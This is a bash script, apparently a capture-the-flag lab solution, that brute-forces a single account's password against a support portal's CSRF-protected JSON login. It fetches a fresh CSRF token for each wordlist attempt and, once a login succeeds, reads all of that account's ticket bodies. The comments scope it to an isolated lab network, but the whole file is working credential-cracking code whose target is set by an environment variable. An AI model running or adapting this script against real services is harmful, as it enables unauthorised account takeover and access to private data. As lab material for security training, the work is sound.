#!/usr/bin/env bash
# G07 RAG lab - misc 11: credential cracking (CTF-scoped, lab target only).
# Brute-forces ONE username against the Werkblick portal login with a wordlist,
# over the CSRF-protected JSON endpoint (fetches a fresh CSRF token per attempt),
# then logs in and reads that account's ticket to capture the flag.
#
# Run from the Kali attacker box on the isolated lab network (10.10.10.0/24):
#   ./crack_login.sh billing              # uses the bundled wordlist.txt
#   ./crack_login.sh billing /usr/share/wordlists/rockyou.txt
#   export G07_TARGET=http://10.10.10.10:8077   # optional, this is the default
#
# This is a scoped lab exercise against a deliberately weak, lab-planted account.
set -euo pipefail
TARGET="${G07_TARGET:-http://10.10.10.10:8077}"
USERNAME="${1:?usage: crack_login.sh <username> [wordlist]}"
LIST="${2:-$(dirname "$0")/wordlist.txt}"
[ -r "$LIST" ] || { echo "wordlist not found: $LIST" >&2; exit 2; }
JAR="$(mktemp)"; trap 'rm -f "$JAR"' EXIT

jstr() { python3 -c 'import json,sys; print(json.dumps(sys.argv[1]))' "$1"; }
meta_csrf() { curl -fsS -b "$JAR" -c "$JAR" "$1" | grep -oP '(?<=name="csrf" content=")[^"]+'; }

echo "# brute-forcing '$USERNAME' at $TARGET/support/api/login"
tries=0
while IFS= read -r pw || [ -n "$pw" ]; do
  pw="${pw%$'\r'}"; [ -n "$pw" ] || continue
  tries=$((tries + 1))
  tok="$(meta_csrf "$TARGET/support")"
  code=$(curl -s -o /dev/null -w '%{http_code}' -b "$JAR" -c "$JAR" \
         -X POST "$TARGET/support/api/login" \
         -H 'Content-Type: application/json' -H "X-CSRF-Token: $tok" \
         --data "{\"name\":$(jstr "$USERNAME"),\"password\":$(jstr "$pw")}")
  if [ "$code" = 200 ]; then
    echo "[+] cracked after $tries tries:  $USERNAME : $pw"
    echo "# reading the account's ticket bodies for the flag:"
    ids=$(curl -fsS -b "$JAR" "$TARGET/support/api/tickets" \
          | python3 -c 'import json,sys; print(*[t["id"] for t in json.load(sys.stdin)["tickets"]])')
    for id in $ids; do
      curl -fsS -b "$JAR" "$TARGET/support/api/tickets/$id" \
        | python3 -c 'import json,sys; t=json.load(sys.stdin); print("#%s %s\n  %s"%(t["id"],t["subject"],t["body"]))'
    done
    exit 0
  fi
done < "$LIST"
echo "[-] no password in $LIST worked for '$USERNAME' ($tries tried)"
exit 1
